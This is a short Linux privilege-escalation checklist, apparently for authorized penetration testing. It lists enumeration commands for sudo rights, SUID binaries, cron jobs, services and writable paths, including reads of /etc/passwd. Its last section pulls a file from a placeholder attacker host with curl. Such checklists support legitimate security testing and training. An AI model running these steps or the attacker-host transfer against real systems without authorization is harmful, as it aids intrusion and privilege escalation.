# Linux PrivEsc Checklist

Back to [Linux PrivEsc](README.md)

## System Information

```bash
id
whoami
hostname
uname -a
cat /etc/os-release
sudo -l
```

## Users and Groups

```bash
cat /etc/passwd
cat /etc/group
getent passwd
last
```

## Sudo

```bash
sudo -l
sudo -V
```

Review each allowed command for file writes, command execution, environment control, or service restarts.

## SUID and Capabilities

```bash
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
```

## Cron and Timers

```bash
cat /etc/crontab
ls -la /etc/cron.*
systemctl list-timers --all
```

Check who can write the script or directory used by a scheduled job.

## Services

```bash
systemctl list-units --type=service --state=running
systemctl cat <SERVICE>
```

Look for writable unit files, environment files, and service binaries.

## Network

```bash
ip addr
ip route
ss -lntup
```

## Files and Permissions

```bash
find / -writable -type d 2>/dev/null
find / -type f -writable 2>/dev/null
getfacl <PATH>
```

## Shells and Transfers

Use only within scope and with authorization. Prefer the simplest transfer that works.

```bash
python3 -m http.server 8000
curl http://<ATTACKER_IP>:8000/<FILE> -o <FILE>
```
